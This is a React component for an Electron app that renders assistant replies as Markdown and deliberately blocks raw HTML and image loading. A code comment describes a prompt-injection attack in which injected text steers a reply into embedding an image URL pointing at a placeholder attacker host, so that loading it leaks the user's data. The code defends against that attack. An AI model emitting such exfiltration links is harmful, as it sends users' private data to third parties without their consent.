import ReactMarkdown from 'react-markdown';
import remarkGfm from 'remark-gfm';

// Assistant replies render as GitHub-flavoured Markdown. Raw HTML in the text is
// not rendered (react-markdown's default), so model output can't inject markup.
// Links open in a new window, which Electron hands to the system browser.
//
// Images are NOT loaded: a reply steered by injected text could embed
// ![](https://attacker/?d=<your data>) and loading it would send the data out
// without a click. They show as a link the user can choose to open.
export default function Markdown({ text }: { text: string }) {
  return (
    <ReactMarkdown
      remarkPlugins={[remarkGfm]}
      components={{
        a: ({ node: _node, ...props }) => <a {...props} target="_blank" rel="noreferrer" />,
        img: ({ src, alt }) => (
          <a href={typeof src === 'string' ? src : undefined} target="_blank" rel="noreferrer" title="外部圖片，點擊後在瀏覽器開啟">
            🖼 {alt || '圖片'}
          </a>
        ),
      }}
    >
      {text}
    </ReactMarkdown>
  );
}
